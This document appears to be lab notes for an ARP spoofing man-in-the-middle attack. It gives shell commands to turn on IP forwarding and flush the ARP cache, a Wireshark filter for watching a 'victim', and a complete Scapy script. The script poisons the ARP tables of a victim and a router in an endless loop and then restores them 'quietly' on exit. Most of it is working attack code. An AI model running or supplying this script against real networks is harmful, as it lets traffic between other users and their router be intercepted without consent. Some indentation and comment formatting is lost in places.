# sudo iptables -P FORWARD ACCEPT
sudo sysctl -w net.ipv4.ip_forward=1
# After that, the internet connection for the victim will be restored.
In Wireshark, to monitor traffic from the victim: ip.src == 192.168.58.129
# Clears all entries from the system’s ARP/neighbor cache and shows detailed statistics before and after the flush.
sudo ip -s -s neigh flush all

from scapy.all import ARP, send
import time
Function to send ARP spoofing packets to the victim

def vittima_spoof(victim_ip, victim_mac, fake_mac, fake_ip):
# Create a forged ARP reply packet
arp_reply = ARP()
arp_reply.op = 2 # Operation type 2 means 'ARP reply' (is-at)
arp_reply.pdst = victim_ip # Target IP (the victim's IP address)
arp_reply.hwdst = victim_mac # Target MAC (the victim's MAC address)
arp_reply.hwsrc = fake_mac # Source MAC (attacker's MAC, pretending to be the router)
arp_reply.psrc = fake_ip # Source IP (spoofed IP, the router's IP)
# Send the packet to the victim (silent mode)
send(arp_reply, verbose=False)
Function to send ARP spoofing packets to the router

def router_spoof(router_ip, router_mac, fake_mac, fake_ip):
# Create a forged ARP reply packet
arp_reply = ARP()
arp_reply.op = 2 # Operation type 2 means 'ARP reply'
arp_reply.pdst = router_ip # Target IP (the router's IP address)
arp_reply.hwdst = router_mac # Target MAC (the router's MAC address)
arp_reply.hwsrc = fake_mac # Source MAC (attacker's MAC, pretending to be the victim)
arp_reply.psrc = fake_ip # Source IP (spoofed IP, the victim's IP)
# Send the packet to the router (silent mode)
send(arp_reply, verbose=False)
Function to restore ARP tables (used as a post-spoofing mitigation)

def leaving_quietly(victim_ip, victim_mac, router_ip, router_mac):
# --- Restore the router's ARP table ---
arp_response = ARP()
arp_response.op = 2
arp_response.pdst = router_ip
arp_response.hwdst = router_mac
arp_response.hwsrc = victim_mac
arp_response.psrc = victim_ip
send(arp_response, verbose=False)


    
        

    
# --- Restore the victim's ARP table ---
arp_response = ARP()
arp_response.op = 2
arp_response.pdst = victim_ip
arp_response.hwdst = victim_mac
arp_response.hwsrc = router_mac
arp_response.psrc = router_ip
send(arp_response, verbose=False)

Check if the script is being executed directly (not imported as a module)

if __name__ == "__main__":
# Define IP and MAC addresses (can be parameterized for flexibility)
victim_ip = "10.0.2.3" # Victim's IP address
victim_mac = "08:00:27:55:44:07" # Victim's MAC address
router_ip = "10.0.2.1" # Router's IP address
router_mac = "52:54:00:12:35:00" # Router's MAC address
attacker_mac = "08:00:27:7e:0b:90" # Attacker's MAC address


    
        

    
try:
    # Infinite loop to continuously send ARP spoof packets
    while True:
        # Spoof the victim to believe the attacker is the router
        vittima_spoof(victim_ip, victim_mac, attacker_mac, router_ip)
        # Spoof the router to believe the attacker is the victim
        router_spoof(router_ip, router_mac, attacker_mac, victim_ip)
        # Wait for 2 seconds before sending the next set of spoofed packets
        time.sleep(2)
except KeyboardInterrupt:
    # When a keyboard interrupt occurs, restore the ARP tables and exit cleanly
    leaving_quietly(victim_ip, victim_mac, router_ip, router_mac)
    print("Exiting... ARP tables have been restored.")